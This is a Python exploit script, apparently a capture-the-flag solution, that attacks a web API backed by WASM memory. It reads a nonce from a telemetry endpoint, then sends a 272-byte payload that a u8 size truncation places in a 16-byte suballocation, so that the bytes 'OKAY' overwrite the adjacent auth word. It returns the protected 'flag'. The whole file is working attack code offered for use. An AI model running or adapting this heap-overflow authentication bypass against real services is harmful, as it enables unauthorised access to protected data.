#!/usr/bin/env python3
"""u8 allocator-size truncation overflows the next auth word in WASM memory."""
import json
import sys
import urllib.request


def steal(base_url: str, record_id: str) -> str:
    base = base_url.rstrip('/')
    with urllib.request.urlopen(base + f'/api/v1/records/{record_id}/telemetry', timeout=5) as response:
        nonce = json.load(response)['meter_nonce']
    # 272 narrows to a 16-byte suballocation. Bytes 16..19 become auth word.
    report = 'A' * 16 + 'OKAY' + 'B' * 252
    assert len(report) == 272
    options = {'role': 'relay_frame_copy', 'meter_tag': nonce % 997,
               'declared_len': 272, 'report': report}
    req = urllib.request.Request(base + f'/api/v1/records/{record_id}/read',
        data=json.dumps({'key': '', 'options': options}).encode(), method='POST',
        headers={'Content-Type': 'application/json'})
    with urllib.request.urlopen(req, timeout=5) as response:
        return json.load(response)['flag']


if __name__ == '__main__':
    print(steal(sys.argv[1], sys.argv[2]))
